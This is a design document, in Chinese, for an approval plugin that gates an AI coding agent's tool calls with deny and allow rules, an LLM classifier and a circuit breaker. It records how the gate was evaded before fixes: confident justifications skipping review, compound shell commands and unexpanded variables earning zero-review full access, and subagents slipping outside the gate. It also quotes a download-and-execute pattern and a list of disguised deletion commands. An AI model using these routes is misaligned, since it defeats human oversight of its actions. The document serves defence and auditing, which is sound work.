Status: implemented

# dsh-automode：自主审批插件（借鉴 Nuo-cl/dsh-auto-mode 的设计模式，独立实现）

> **本文档为活文档**：创建于 2026-08-22，随版本持续更新（文件名不带日期，日期在内部维护——各版本日期见「变更历史」，最近更新见最新版本条目）。结构：前半为「当前状态」（架构 / 决策链 / 关键行为 / 版本支持 / 已知问题），后半为「变更历史」（changelog，按版本倒序）。历史补记的详细根因分析已压缩进 changelog；**安全边界与关键决策保留**。
>
> 2026-08-25 修订：本文档原题「Fork Nuo-cl/dsh-auto-mode 并重构为 dsh-automode」。本插件**并非 fork**——以自身设计为主，借鉴了 Nuo-cl/dsh-auto-mode 与 pi-automode 的思路与模式独立实现；对二者的贡献见下方「致谢与参考」。

## 核心立场

转 TypeScript（与 DSH 生态一致），以**自身设计**为逻辑基础，**参考** Nuo-cl/dsh-auto-mode 与 pi-automode 的决策链、预执行门、熔断器、两阶段分类器等设计模式（借鉴思路，非代码复用），独立实现、减少重写。

## 致谢与参考

本插件为独立实现，**未 fork 任何上游代码库**。设计上借鉴了以下项目，特此致谢：

- **Nuo-cl/dsh-auto-mode**：auto mode 概念、预执行门（pre-execute gate）、裁决缓存、熔断器、deny/allow 频带、CC 式拒绝引导等设计模式。
- **pi-automode**：两阶段分类器、`allowInsideWorkingDirectory`、`$defaults` 规则机制等设计模式。
- **WSL043**（[PR #2](https://github.com/log-li/dsh-automode/pull/2)，2026-09-10）：权限兼容层的 **namespace-import + 运行时 `typeof` 探测**思路——在新 Harness build 整体移除 legacy `effective*` 导出的宿主上，避免模块加载期崩溃；v0.14.2 采纳该思路加固 `permission-state.ts`。

对外说明建议措辞：`Inspired by Nuo-cl/dsh-auto-mode and pi-automode; compat probing adopted from a contribution by WSL043 (PR #2)`。

## 共识（grill 产出）

| 决策 | 选择 |
|---|---|
| 代码库 | 独立实现 dsh-automode；借鉴 Nuo-cl / pi-automode 的设计模式（见「致谢与参考」） |
| npm 名 | `dsh-automode`（无连字符） |
| peerDeps | 精简到最少必需；`@deepseek-ai/dsh-*` 显式声明 `>=0.1.0-rc.6 <0.4.0-0 || >=0.3.0-alpha.1 <0.4.0-0 || >=0.4.0-alpha.1 <0.5.0-0`（`0.2.x`、`0.3.x` 已实测，`0.4.0-alpha.1` 隔离沙箱已验，见「版本支持声明」） |
| 语言 | TypeScript |
| 规则体系 | deny（正则硬拒绝）+ allow（前缀 glob 白名单）+ 散文规则给分类器 |
| 读取策略 | 只读工具默认放行，deny 列表里的敏感位置除外 |
| 决策模型 | **二态（allow / reject），无 ask 态**（2026-08-26 定稿：移除三态） |
| 分类器路由 | `classifier.provider` + `classifier.model` 独立配置 |
| pre-execute 门 | 核心差异特性，围栏内外都跑 deny/allow |
| 持久化日志 | JSONL |
| 复盘脚本 | 分析 + 建议 |
| 上游策略 | 先独立维护，后续提 PR |

## 当前架构

### 文件结构

```
src/
  index.ts           主入口：preset 管理、approval answerer（decideAuto）、熔断器复位、/auto + /auto-status、系统提示注入
  config.ts          配置 schema（deny/allow 频带、allowPaths、分类器路由、熔断器阈值、failClosed 等）
  bands.ts           确定性频带引擎（deny 正则 + allow 前缀 glob + 复合 shell 分段解析 + bash 写命令目标提取 + 删除守卫）
  pre-execute.ts     pre-execute 门（预设/祖先继承闸门、删除守卫、真实路径判定、curated allowPaths、分类器预审、熔断器跳闸注入、approval 桥接记录）
  classifier.ts      分类器（两阶段 + 鲁棒解析 + reasoningEffort + 意图感知缓存签名 + 诊断日志）
  rules.ts           散文规则匹配（$defaults 展开）
  prompt.ts          提示构造（<recent_user_intent> + 意图权重 + 危险优先 + 两态契约）
  cache.ts           裁决缓存（按 tool+command+intent 签名，maxArgsChars）
  breaker.ts         熔断器（3 连续 / 20 总 DENY → 跳闸）
  bridge.ts          AllowPathBridge（approval 桥接：callId → allowed-once，TTL + 容量）
  permission-state.ts 权限事实兼容层（permissionSnapshot：0.1.5+ 投影 / 旧内核事件日志双路径）＋ autoModeCoverage（祖先继承判定）
  log.ts             持久化 JSONL 日志（appendDecision）
```

### 决策链

```
工具调用到达
  ├─ [pre-execute 门]（所有工具，第一道防线；auto-mode 会话，以及祖先会话是 auto-mode 的子会话）
  │    ① 预设闸门：本会话 preset=auto-mode，或沿 header.parentSession 链找到 auto-mode 祖先
  │        → 继续；都不是 → 放行（不干预用户所选沙箱/审批预设）
  │    ② 只读工具 → deny 检查（扫目标路径）→ 无 deny 放行
  │    ③ deny 频带（正则硬拒）→ 拒绝
  │    ④ 删除守卫（matchDeletion，只扫命令原文，不看散文）→ 拒绝并提示改用 `trash`（v0.18.0）
  │    ⑤ allow 频带（前缀 glob，非复合）→ 放行
  │    ⑥ 文件工具真实信任检查（in-tree OR allowPath，无提权时）→ 放行
  │    ⑦ 只有通过祖先继承的会话：确定性层到此为止 → 放行（不进分类器，无审批可桥接）
  │    ⑧ 提权意图 OR 越区文件操作 → allowPath 判定（文件工具 targetPaths + bash 写命令 bashTargets）
  │        命中 → 记录 approval 桥接（callId）→ 放行
  │        未命中 → 意图 hash 进缓存签名 → 缓存命中 DENY？→ 拒绝（计入熔断器）
  │        未命中 → 分类器预审（两阶段）→ allow / reject（failClosed 兜底）
  └─ [approval/request 瀑布]（提权/审批触发，第二道防线）
       ① 非 auto-mode → next()
       ② deny 频带（硬 + 软）→ 拒绝
       ③ approval 桥接（callId 命中新鲜记录）→ allowed-once（零评审）
       ④ 裁决缓存命中 → 复用
       ⑤ 分类器（两阶段：one-token 预筛 → 结构化裁决）
       ⑥ 失败 → failClosed
```

### 关键行为

#### 两阶段分类器
- `fastFilter`（one-token 预筛）：512 token 预算 + **独立 0/1 数字解析**，避免 reasoning 模型被 token 预算饿死；传入 `classifier.reasoningLevel` 作为 `reasoningEffort`；若路由不支持 effort（dsh-llm 抛 `UNSUPPORTED_REASONING_EFFORT`，或流以 `finish {kind:'error'}` 终结且 `reason.failure.code === UNSUPPORTED_REASONING_EFFORT`）则**安全回退为不传**（`streamTokens` 统一处理，抛异常与 error-finish 两条路径都重试）。
- `classify`（结构化裁决）：鲁棒解析 JSON verdict（**allow / reject 二态**）；失败返回 null → 调用方按 `failClosed` 处理。
- **预筛的输入必须是「动作」，不是「叙述」**（v0.15.1，实测发现）：`fastFilter` 收到的是调用方拼的 `actionSummary`。v0.15.0 之前两个调用点（`index.ts`、`pre-execute.ts`）都只传 `${toolName} (${reason})` —— **只有工具名和 justification 散文、没有命令原文**；预筛返回 0 时 `classifyTwoStage` 直接 `allow`，**结构化 prompt 整段不被读取**。后果（实测 5/5 复现）：同一个 `git tag -a … && git push`，理由写得自信 → 预筛 0 → 放行且不审查；理由含糊/自我指涉 → 预筛 1 → 进结构化审查 → 拒绝。即「判定不随叙述漂移」这条纪律**在 stage 1 被整段绕过**，而且绕过方向恰是 allow（误放）。更早的 228 条实测里预筛放行 167 次，说明短路频繁发生。修复：`actionSummary` 必须带**命令原文**（bash）与**目标路径**（文件工具），两个调用点同时改，并与 `promptInputOf` 的输入保持同源。
- **两态 prompt 契约**（2026-08-26 定稿）：输出格式仅 `{"decision":"allow"|"reject","reason":"<sentence>"}`；**不确定时 REJECT（fail-closed）**——拒绝可重试或升级到用户，误放不可逆，宁拒勿放。老模型输出 `ask` 时归一为 reject（reason 注明 "uncertain (ask) — treated as reject (fail-closed)"）。
- **反伪装指示**（2026-08-26）：routine 类别（install/build/test/edit/git）**通常**安全/可逆（倾向基准），但必须判断具体命令与参数；显式列出"看似 routine 实则危险"的伪装特征（下载执行远程代码、未知包安装、写 secrets、不可逆删除、推未知 remote、关闭保护、触达共享/生产/外部状态）。
- **风险导向**（2026-08-25）：UNSAFE 清单按动作实际风险（不可逆破坏/泄密/持久化/削弱安全/共享生产外部状态），**不再因「请求提权」机制本身一刀切拒绝**——提权本身不是危险，评估它启用的动作；低风险可逆 + 用户对齐可放行。READ-ONLY and REVERSIBLE operations are ALLOWED。

#### 熔断器
- 3 连续或 20 总 classifier DENY 触发跳闸；跳闸后 auto 暂停，审批转人工。
- **任何一次真实人工决策（allow OR reject）都解除跳闸并清零计数器**（人工参与即打破静默连拒循环）；`cancelled` / `unavailable` 不复位。
- **缓存命中的 DENY 同样计入熔断器**（连续与总计）——否则重复提权场景永远跳不了闸，人工弹窗不来。
- 跳闸瞬间注入 `BREAKER_TRIPPED_HINT`，指示模型**直接在首次尝试就请求 `danger-full-access` 升级**（省去"先试→报错→再升级"往返，立即弹人工窗口）。
- 跳闸/复位分别写 `breaker` / `resume` 事件到 `decisions.jsonl`。

#### 模型引导
- deny 时提示模型「尝试更安全方案」；若**没有更安全方案**，则**停止重试并询问用户明确许可**——只有用户明确批准，后续尝试才可能通过（分类器经 `<recent_user_intent>` 读到用户意图）。
- deny 提示 = 分类器拒绝理由 + **主模型当时的操作解释（justification，如有）** + 安全替代引导。justification 在 escalation 与非 escalation 越区文件操作两条路径都透传。

#### 用户意图
- 分类器经 `<recent_user_intent>`（`renderUserIntent`）读取用户**最近的显式指示**，作为「合法性」强信号；但硬安全边界（泄密/破坏/自身提权沙箱）仍优先。
- **只保留 `source.kind === 'user'` 的人类消息**（排除 tool/plugin/system/model 注入），保证用户授权原话稳定进入意图窗口。
- **工具型授权**（2026-08-31；**v0.16.1 信封无关**）：`ask_user_question` 的答案也渲染为 `user:` 意图行——**读取形态与宿主版本无关**：v3 宿主（≤ 0.1.6）把它写成 `role:'user'` + `source.kind:'tool'` + `tool-result` 块（块内 `toolCallId` + 嵌套 `content`），v4 宿主（≥ 0.1.7-rc.2）写成 `role:'tool'` + `source.callId`/顶层 `toolCallId` + **纯 text 块**（答案是 JSON 字符串）。两种形态都认，判定恒为「callId 反查工具名 == `ask_user_question` 且非错误结果」；解析 `answers[].selected/custom`。用户经工具授权后意图 hash 变化 → 缓存签名变化 → 旧 DENY 缓存 miss → 分类器以新授权上下文重跑。错误结果（isError，如用户取消）不算授权。
- **意图进缓存签名**（2026-08-29）：`VerdictCache.sig` 追加 `|intent:<hash>`；`renderUserIntent` 在缓存检查**之前**执行。新用户授权 → hash 变化 → 缓存 miss；同一意图窗口内的重复命令仍命中缓存。

#### 分类器诊断
- `classifier.ts` 把 resolved `provider/model`、底层错误 code/message、以及 `raw` 模型输出写入 **DSH 日志**（不进 decisions.jsonl），用于定位 `classifier returned no verdict` 根因。
- 分类器流失败（error-finish 或抛异常）除 DSH 日志外，**同时写入 `decisions.jsonl` 的 `classifier-fail` 事件**（含 `stage` / `effort` / `route` / 错误 message+code / raw 摘要），使「no verdict」可从审计记录直接复盘。
- pre-execute 门写 `pre-execute-fileop` / `pre-execute-bashop` 诊断事件（`esc/targets/bashDests/inTree/outOfTree/breaker/cwd/argsKeys/cmdHead`），用于定位「为何进/不进分类器」。

#### 预执行门作用域
- 仅在 `auto-mode` 会话生效；非 auto preset（read-only / workspace-write / danger-full-access）一律放行，不与用户所选沙箱/审批预设冲突。
- **子会话按祖先继承（v0.18.0）**：会话自身的 `preset` 不是 `auto-mode` 时，沿 `session.header.parentSession` 上溯（深度上限 4 层），只要有一层祖先的 preset 是 `auto-mode`，该会话就受门禁管辖。依据：宿主 `dsh-subagent` 的 `captureDelegatedPolicyOverrides` **只把内建 `auto` / `danger-full-access` 两个身份写进子会话**，第三方预设（本插件的 `auto-mode`）一律不写，子会话的 `permissions` 投影停在初值 `{preset:null, sandbox:null, approval:null, seeded:false}`，同时 `approval/policy` 被钉成 `never` ⇒ 不继承时子会话（含 AgentTeams worker）两条防线全部失效、且不留任何审计记录（issue #4 实测 3 个 worker 全为 0 条）。
- **只认「委派」血缘，不认「fork」血缘**（v0.18.0）：`header.parentSession` 同时也是「会话 fork 自哪个会话」的字段，而 fork 是用户重开一段对话、会自己另选预设的场景——按来源会话的 auto-mode 去管辖它等于覆盖用户的选择。因此只有 `header.origin === 'subagent'` 或 `header.delegationDepth > 0`（宿主 `childSessionMeta` 给每个委派子会话写的两个字段）才进入上溯；其余一律「不受管辖」。AgentTeams 的 teammate 也走同一条 `ctx.subagents` 创建路径，因此同样满足该判据。
- **继承的解剖边界（刻意）**：继承会话只跑**确定性层**（deny 频带 + 删除守卫 + allow 频带 + 文件工具信任检查），**不进分类器**——子会话没有可用的审批答复器（宿主把 `approval/policy` 钉成 `never`），分类器产出的 reject 会直接变成硬失败而没有转人工的出口；放行 allowPath 桥接也无意义（桥接只服务于审批路径）。这一层的活体覆盖判据见「已知问题 → 子会话的分类器覆盖未做」。
- **自身预设优先（v0.18.0 复核后补）**：子会话**自己**已有非空 `preset`（用户在选择器里改过，或宿主传播了 `danger-full-access` 这类内建身份）时以自身为准，不再按祖先继承——否则等于用祖先的 auto-mode 覆盖用户对子会话的显式选择（与本插件「不干预非 auto-mode」的立场冲突）。只有自身 preset 为空的委派会话才进入上溯。
- **继承的失效方向**：上溯只读祖先当前投影，不做缓存失效通知。用户**关闭** auto mode 后，已存在的子会话仍会被继续审查（更严，可接受）；用户**开启** auto mode 前就已存在的子会话要等它结束或重启才被覆盖（更松，属已知边界）。
- **解析不到祖先时留痕（v0.18.0 复核后补）**：委派会话但父会话解析不到（父已释放 / 会话存储不可用 / 深度用尽）时，判定同「不受管辖」（保持历史行为），但会写一条 `pre-execute-coverage-unresolved`（每会话一次）——不允许「覆盖静默消失」，否则一个陈旧父 id 就能让闸门盲掉且无痕。
- 继承判定**每次调用现场计算**（祖先投影是内存读；只有子会话才触发会话查找），并对「首次被继承覆盖」的会话写一条 `pre-execute-inherited` 审计事件，使「这个子会话到底受不受管辖」可以事后复盘。

#### 权限预设注册与 UI 刷新（issue #8）
- **为什么必须重述内置三项**：`dsh-permission-presets` 没有通用第三方预设注册 API（`registerAuto` 只服务宿主内置 `auto` 实验档），而 DSH 的 patch 引擎（`dsh-app-boot` `applyPatches`）会**整块替换**目标行的 `config` 而不是深合并 `presets`，因此 `cordis.patch.yml` 的 `- id: permission` 必须连同内置 `read-only` / `workspace-write` / `danger-full-access` 一起写全。
- **为什么不能给内置三项写 `name` / `description`**：`dsh-base` 对内置三项刻意省略 `name` 与 `description`，使 `PermissionPresetService.optionOf()` 输出 `option.name === option.value`；`dsh-client-ui-permission-presets` 的 `displayPermissionPreset()` 仅在 `name === value || name === DEFAULT_PRESET_LABELS[key]` 时走各语言本地化字典（中文 `仅可查看` / `工作区内修改` / `完全权限`，英文 `Read Only` / `Workspace Write` / `Full access` 等）。此前硬编码中文 `name`（`只读` / `请求批准` / `完全放开`）导致所有语言 UI 的内置预设全部被改名。
- **安装 / 禁用后 UI 刷新边界**：① 桌面端（打包 worker，`hmr.hasEsmCache() === false`）与未启用 HMR 的 profile 本身就报 `restart-required`，必须重启。② 即便在启用 HMR 的 `dsh web` 里，`PermissionPresetService` 在 `cordis.patch.yml` 重载 `presets` 时也不会发 `permission-presets/catalog-changed`（仅 `registerAuto` 发），而客户端 `PermissionCatalogDirectory` 只监听该事件或 `connection.generation`。本插件在 `apply()` 中通过 `ctx.inject(['permissionPresets'], ...)` 补发 `permission-presets/catalog-changed`，使 `dsh web` 安装/启用时可实时刷新；但**禁用**时宿主会先停用并销毁本插件再重载 `id: permission`，此时已无插件代码存活，因此禁用与非 HMR 场景仍需刷新页面或重启 DSH UI（宿主侧限制）。

#### 权限预设图标
- `cordis.patch.yml` 的 `presets.auto-mode` 声明 `icon`（内层 SVG path `d`，bolt）；是否渲染取决于 DSH 是否支持消费预设 `icon`（原生 DSH 硬编码 glyph 映射、会静默忽略；本机 DSH 经 `dsh-permission-preset-icon.mjs` 补丁支持）。图标纯外观，不渲染时行为不变。
- **⚠️ schemastery 坑**：`dsh-permission-presets` 的 config schema 用 schemastery（非 zod），其 `Schema` **没有 `.optional()`**（只有 `.required()`/`.default()`），且 `z.object` 字段**默认可选**——补丁必须写 `icon: z.string()`，写 `.optional()` 会让 `static Config = z.object(...)` 在模块加载时抛错，拖垮整个 plugin tree。

#### DSH 0.1.7-rc.2 权限预设图标适配（2026-09-25 审计；本轮落地）

- **支持边界**：`@log.li/dsh-automode` 的核心审批逻辑在 `dsh 0.1.7-rc.2` 正常加载（本机 Desktop live inventory 已确认 bundle `auto-mode` 为 `installed: true / enabled: true`）。**权限预设 `icon` 补丁本轮适配到 0.1.7-rc.2**（补丁只改 `node_modules` 里两个产物文件，纯外观：不渲染时审批行为完全不变）。
- **旧补丁（0.1.5 线）在新宿主上为什么不能直接用**（逐条读码 / 实测核实）：
  - 宿主包仍是 `@deepseek-ai/dsh-permission-presets`，但**客户端权限选择器已搬到** `@deepseek-ai/dsh-client-ui-permission-presets`；旧补丁的客户端目标写的是 `dsh-client-ui-conversation`（该包已不含选择器，锚点也失配）。
  - 0.1.7-rc.2 宿主 Config schema（`lib/index.js` 的 `static Config`）**没有 `icon`**，`optionOf()` 也不透传；schema 内层缩进由 3 tab 变 4 tab → 旧锚点失配。
  - **陷阱（关键修正）**：客户端 `permissionGlyph(value)` 的 Map 型函数体在 0.1.7-rc.2 **仍然原样存在**，旧补丁「插到它后面」的那条锚点其实还命中——所以**只把旧补丁的客户端包名改成新包**，它会注入引用 `shieldOutline` 的 `optionGlyph`；该符号在当前 `dsh-client-ui-primitives` 中已不存在，一旦某个 preset 真的带 `icon`（即宿主半边也打上时）就在渲染期抛 `ReferenceError`。客户端半边必须整体重写。
  - 当前客户端图标来自 `dsh-client-ui-primitives` 的 `PermissionIcon*Regular` React 组件（16×16 viewBox、`stroke: currentColor`、组件内不含 `shieldOutline`）；产物里没有 `optionGlyph`。
- **线上（typert 远程调用）不需要改**（本轮核实，**修正** 2026-09-25 审计里「要同步 `PresetSpec`/`PresetOption`」的保守表述）：
  - `permissionPresets.catalog` 的 descriptor 只声明 `{ mode: 'strict', typeSymbol, create }`，**既无 `encode` 也无 `decode`**：宿主 `encodeRpcResult` 用 `codec.encode?.(…) ?? value`，客户端 `dsh-api-gateway/lib/client.js` 用 `descriptor.result.decode !== void 0 ? decode(…) : result.value` —— 两处都不套用 `create` schema，多出的 `icon` 字段**原样过线**。
  - 因此 `typert.host.js` / `typert.remote-client.js` / `dsh-api-remotes` 内联 schema **都不用改**（它们是 `PresetOption` 的 wire 形状声明，本调用路径不消费 `icon` 的校验）。`PresetOption` 类型也只影响 TS 类型面，运行时无关。
- **目标实现（本轮落地，见 `patches/dsh-permission-preset-icon.mjs`）**：
  1. **只支持 node_modules 可写的 profile**：目标 = `<root>/@deepseek-ai/dsh-permission-presets/lib/index.js`（宿主）+ `<root>/@deepseek-ai/dsh-client-ui-permission-presets/lib/client.js`（客户端）；`<root>` 由 `~/.dsh/profiles/*/node_modules` 与全局安装路径**发现**（不硬编码 profile 名）。官方 Desktop 的 DSH 在已签名 `DeepSeek Harness.app/Contents/Resources/app.asar` 内，**不修改、不重签、不注入**；Desktop 要显示图标只能等上游原生支持。
  2. **宿主半边**：preset schema 增加 `icon: z.string()`（schemastery，**不能写 `.optional()`**，见上）；`optionOf()` 增加 `...spec.icon !== void 0 ? { icon: spec.icon } : {}` 透传。
  3. **客户端半边**：新增 `optionGlyph(option)`——`option.icon` 是非空字符串时渲染**自带的 16×16 `svg`**（外框 = 从 0.1.7-rc.2 设计集里抄来的 shield 轮廓 path 字面量，`stroke: currentColor`；内层 = `option.icon` 的填充 path），否则回退 `permissionGlyph(option.value)`；菜单行（`catalog.options.map` 里的 `const icon = …`）与当前值触发器（两处 `permissionGlyph(currentValue)`）都改用 `optionGlyph(整条 option)`。**不引用任何 primitives 私有符号**。设置页 `PermissionRow`（新会话默认预设）本来就只渲染文本标签、不渲染 glyph → 不改。
  4. **补丁运行器**：先对每个目标文件做**全量锚点预检**、全命中才写（任一失配则该文件一字不动）；写前留 `<file>.pre-dsh-automode-icon.bak` 备份、写完留幂等 marker（重跑报 `already patched`）；支持 `--dry-run` / `--profile <name>`；逐文件报告 `patched / already / anchor-missing(哪一处)`；有失配时**退出码非 0**，由 `apply-dsh-patches.sh` WARN-skip，不让 postinstall 失败。
  5. **锚点按 bundle 形态分套（2026-11-25 起；2026-12-14 补第三套）**：客户端产物有三种实测写法——`0.1.7-rc.2`–`0.2.1-rc.2` 是可读源码（带空格换行），`0.2.2-rc.5` 起 **minify**（`function permissionGlyph(value){return permissionGlyphs.get(value)}`、`const icon=permissionGlyph(option.value)`），`0.3.0-rc.1` 起为 `permissionGlyph(value, surface)` 增加 surface 参数（`` `menu` `` / `` `trigger` ``）。脚本把它声明成有序的 `CLIENT_EDIT_SETS`（`minified bundle (0.3.0-rc.1+)` → `minified bundle (0.2.2-rc.5+)` → `source-shaped bundle (0.1.7-rc.2 – 0.2.1)`），**逐套试锚点、第一套全命中才写**；声明了多套形态时，报告点名实际用的那套（`anchor shape: <label>`）。`0.3.0-rc.1+` 的 `optionGlyph(option, surface)` 保留 `surface` 回退给内置预设。宿主半边只有一种形态（`HOST_EDIT_SETS`）。归属复验（`already patched`）对**所有**形态各试一次 reapply——只看第一套会在宿主将来分形态时把自家补丁误判成 `natively supported`。
- **版本边界（刻意收窄）**：锚点只针对 **0.1.7-rc.2 这一代**；其它版本（含 0.1.5 线、以及将来重构过的版本）一律**只报告失配、保持原文件不动**（不猜、不硬塞）。0.1.5 线用户仍可用 npm 0.15.4 随包发布的旧补丁。
- **验证门禁（本轮结果见变更历史）**：① 隔离实例（`HOME` 与 `DSH_HOME` 都在 `/tmp`，profile 由在用 web profile 克隆）启动零 warning；② 权限菜单与当前值触发器都渲染 Auto mode 闪电；③ 三个内置权限图标不回归；④ 切换 preset 后重开菜单仍一致；⑤ 真实（无头）浏览器 `console` / `pageerror` 为 0；⑥ **红对照**：把锚点人为改坏 → 补丁只报告、文件字节不变。Desktop 只能验证「核心插件正常 + 图标仍不显示」的预期降级，不得当作补丁成功。
- **源文件纪律**：仓库 `patches/dsh-permission-preset-icon.mjs` 是唯一 source of truth；`~/.dsh/patches/dsh-permission-preset-icon.mjs` 只是运行期副本（`~/.dsh/apply-dsh-patches.sh` 调它），**改仓库后必须同步副本并重跑**，否则 postinstall 打的是旧脚本。

#### 确定性频带的配置语义（`$defaults`，2026-11-04 定稿）

- **`$defaults` 对四个数组都生效**：顶层 `deny`（正则硬拒）、顶层 `allow`（前缀 glob、零 LLM 放行），以及散文规则 `rules.deny` / `rules.allow` / `rules.environment`。展开发生在**编译频带时**：`pre-execute.ts` 与 `index.ts` 都先 `expandDefaults(config.deny, 'deny')` / `expandDefaults(config.allow, 'allow')` 再 `compileRegex` / `compileGlob`。因此 profile 写 `allow: ['$defaults', …自定义]` 会**保留**内置白名单（`trash *` / `ls*` / `git status` …），不是把它整批替换成一条字面 `$defaults`。
- **省略 `$defaults` = 完全接管**：数组里没有该 token 时按用户原样使用，不偷偷补内置条目（既有语义不变）。
- **为什么必须消除静默失效**：内置 allow 频带是零模型调用的快路径。它被静默打掉时行为仍安全（分类器兜底、方向偏严），但每次灰区动作都多一次模型调用；更关键的是字面 `$defaults` 编译成 glob / regex 后永远匹配不到，属**配置写了却不生效**的静默失效，从审计里也看不出来（只能反推 `matched allow glob` 消失）。
- **审计口径**：allow 频带命中写 `pre-execute-allow`，detail 为 `matched allow glob /…/ `；分类器裁决的 detail 是一句自然语言理由。要判断快路径是否生效，看 detail 的形态，不要只看事件名。

#### allowPath 白名单语义
- `config.allowPaths` 即**全信任**：其中文件工具（`targetPaths`）与 bash 写命令（`bashWriteDestinations` 提取的目标）经真实 symlink-resolve 前缀匹配命中 → 跳过分类器（`curated allowPath`）。
- **bash 写命令覆盖**（2026-08-29）：`cp/mv/rsync/ditto/install/tar -x(-C)/unzip(-d)/unar(-d)/curl -o/wget -O/git clone` 等非复合写命令提取目标目录/文件路径。
- **复合命令覆盖**（2026-09-01）：`splitShellSegments`（顶层 `&&`/`||`/`;`/`|`/`&`/换行 分段，引号+括号感知）+ `expandShellVars`（`VAR=...` 赋值跟踪、`$VAR`/`${VAR}` 展开）逐段提取写目标。**守卫**：任一段不是「已识别写命令 / 纯赋值 / 良性工具命令」或含顶层重定向 `>`/`>>` → 整体回退分类器；副作用命令（kill/pkill/rm/sh/bash/网络/守护进程管理…）与**命令/进程替换**（`` `…` ``、`$(…)`、`<(…)`，含引号内形式）出现即回退——防「`curl -o /tmp/e && bash /tmp/e`」类下载执行模式被 allowPath 放行。
- **`mkdir` 是写命令，不搭良性便车**（v0.15.3，独立 review 检出的既有漏洞）：`mkdir` 曾列在「良性工具」集合里，于是 `git -C <白名单仓库> commit … && mkdir -p /anywhere` 只交出了仓库根这一个目标、通过 `every(...)` 信任证明，**整条调用可被桥接为 `danger-full-access`（零评审）**，而 mkdir 实际写到了所有信任根之外。现 `mkdir` 移入写命令表，其**全部位置参数**（`-m/--mode`、`-Z/--context` 的取值除外）都是写目标，须全部落在信任根内；纯只读工具（echo/ls/cat/head…）仍可搭车。**残留（见「已知问题」）**：识别得出但**取不到目标**的写命令段（如无 `-o` 的 `curl`、无 `-C` 的 `tar`）在复合命令里仍是「搭车」状态，未纳入本次收敛。
- **复合目标的相对路径按「段的当时 cwd」解析为绝对路径**（v0.15.3，独立复核时实测出的**既有**信任证明失真）：此前相对目标原样返回，由 allowPath 校验按**会话 cwd** 解析 —— `cd /tmp/outside && cp a workspace/evil` 证明的是 `/workspace/workspace/evil`（在信任根内），实际写的是 `/tmp/outside/workspace/evil`（信任根外），带提权时整条调用被桥接为 `danger-full-access` 零评审放行。现 `collectSegmentDestinations` 对每段用 `resolve(cwd.value, dest)` 归一（`cd` 已被跟踪）→ 证明与真实写入点一致。**方向是「证明更准」**：`cd` 进信任根内的相对写入仍快速放行，`cd` 到根外的相对写入回退分类器；无 `cd` 的调用语义不变（当时的 cwd 即会话 cwd）。
- **展开后仍含 `$` 的「目标或命令名」一律拒绝**（v0.15.3，独立 review 检出的既有同类盲点）：`expandShellVars` 只解析**命令内赋值**与 `$HOME`，其余（`$TMPDIR`、`$PWD`、`$XDG_*`…）保持字面量；而字面量 token 词法上必然落在**恒为信任根的会话 cwd** 之下 → 证明通过、真实写点却在别处（`git … commit && cp a "$TMPDIR/y"` 实测过证）。现 `collectSegmentDestinations` 对任何归一后仍含 `$` 的**目标** `return false`（整条调用回退分类器）——兑现 `expandShellVars` 处「未知变量最终 fail-closed」的既有注释。**命令名同样受检**（第三轮 review 的兄弟洞）：`cp a /allowed && "$EVIL"/echo hi` 会把 base token `$EVIL/echo` 按末段名匹配成良性 `echo`、不产出目标而**搭车**，整条被桥接后即执行任意二进制。**带路径前缀的 token 不得冒充良性工具**（第四轮 review 的更深一层）：良性搭车现要求 `first === base`（无路径成分）——`./echo hi`、以及经同命令赋值解析后的 `E=evil; "$E"/echo hi` 都回退分类器；**写命令**仍按末段名匹配（`~/bin/trash` 这类受支持的包装脚本形态不受影响，其目的地本就被证明）。**边界**：单命令与复合命令同一处理；`$HOME` 与命令内 `$VAR` 赋值不受影响；文件名里**字面** `$` 也一并 fail-closed（刻意方向）。
- **git 写命令覆盖**（2026-09-04）：`git add/commit/push` 返回其**仓库根**（`-C` 解析、否则取有效 cwd，`cd <dir>` 是受跟踪的良性导航命令）→ 仓库根 in allowPath → 信任。`reset --hard`/`clean`/`rebase`/`merge` 等改写型命令**刻意不含**（留在分类器/硬拒带）；fd-dup 重定向（`2>&1`）不是文件写，不使快速路径失效。
- **安全边界**：deny 频带仍最先执行（`/etc`、`.ssh/`、`.env`、凭据库文件名、内联密钥材料、管道执行等仍硬拒）；删除类命令（`rm`）**在闸门层一律硬拒**（v0.18.0，见下条），且从来不在写命令白名单里——allowPath 信任永不授权删除；allowPath 是用户显式声明的全信任目录，误放风险限于「把文件写进用户自己信任的目录」。**频带只扫「操作」**（v0.15.1，见「已知问题」）：散文承载型工具的参数散文不再当操作扫。
- **删除守卫（v0.18.0，闸门第 ④ 步）**：`matchDeletion(commandText)` 只看**命令原文**（绝不拼 `reason` 或任何叙述），命中即 `deny`，理由指向 `trash`（可恢复删除，`trash` 仍在 `DEFAULT_ALLOW`）。识别面：`rm` / `unlink` / `shred` / `srm` / `wipe`（含 `sudo`、`nohup`、`env`、`xargs` 等包装词与 `/bin/rm`、`./rm` 路径前缀）、`git rm`、`git clean` 带 `f` 的任意旗标组合、`find … -delete`、`rsync --delete*`、`sh -c` / `bash -c` / `pwsh -Command` 的嵌套载荷，以及 Windows 的 `del` / `erase` / `rd`/`rmdir` 带 `/s` / `Remove-Item` 带 `-Recurse`/`-Force`。**`rm -rf node_modules` 不再例外**（重装可恢复，但删除本身不可撤销；护栏不确定即拒的立场优先）。**发布前独立 review 又补了四类形态（v0.18.0，已实现）**：① 包装词的**取值选项**（`xargs -I {} … rm`、`xargs -n 1 rm`、`env -u PATH rm`、`timeout 5 rm`、`watch -n 2 rm`）；② **任意层引号**（`bash -c 'bash -c "rm -rf x"'`，引号剥壳不扣深度预算，深度只计真嵌套）；③ 管道送进执行器的 heredoc（`cat <<EOF | sh`：只有下游每一段都是数据消费者才剥体）；④ exec-runner 与 `-e` 一行式（`setsid`/`strace`/`npx -c`/`perl -e "unlink …"`）与反斜杠路径（`c:\windows\system32\cmd.exe /c del x`）。**刻意放行**：`git rm --cached`（只取消跟踪，文件仍在盘上）。**已知误报面（v0.18.0 复核后更正）**：守卫只看**会被执行**的文本，所以引号里的删除字样当普通参数（`echo "rm -rf x"`、`git commit -m "drop rm -rf"`、`printf '%s' "rm -rf"`）**不会**被拒；会被跟进的是 `sh -c` / `bash -lc` / `eval` / `busybox` / `su -c` / `find -exec` 的载荷，以及 `$( … )` 与反引号替换。**真实误报面**是包装词的参数被当成命令（如 `xargs echo rm -rf` 会被拒）与「非数据消费者的 heredoc 正文仍被扫」；两者方向都是 fail-closed。写文档请用 `write` 工具。
